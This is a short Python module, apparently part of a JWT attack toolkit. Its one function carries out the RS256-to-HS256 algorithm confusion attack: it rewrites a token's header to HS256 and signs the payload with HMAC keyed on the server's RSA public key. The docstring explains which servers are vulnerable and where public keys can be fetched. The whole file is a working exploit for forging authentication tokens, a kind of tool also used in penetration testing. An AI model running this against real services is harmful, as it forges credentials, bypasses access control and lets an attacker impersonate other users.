import hmac
import hashlib
import json
from pathlib import Path

from .utils import decode_token, b64url_encode


def rs256_to_hs256(token: str, public_key_path: str) -> str:
    """
    Algorithm confusion attack: sign an RS256 token as HS256 using the server's
    RSA public key as the HMAC secret.

    Exploits servers that:
      1. Accept both RS256 and HS256 tokens, AND
      2. Pass the same 'key' object to both verify() calls,
         so the RSA public key bytes become the HS256 secret.

    The attacker controls the algorithm field and knows the public key
    (often fetchable from /jwks.json or /.well-known/openid-configuration).
    """
    public_key_bytes = Path(public_key_path).read_bytes()

    header, _, _ = decode_token(token)
    original_payload_b64 = token.strip().split('.')[1]

    header['alg'] = 'HS256'
    new_header_b64 = b64url_encode(json.dumps(header, separators=(',', ':')).encode())

    signing_input = f"{new_header_b64}.{original_payload_b64}"
    sig = hmac.new(public_key_bytes, signing_input.encode(), hashlib.sha256).digest()

    return f"{signing_input}.{b64url_encode(sig)}"
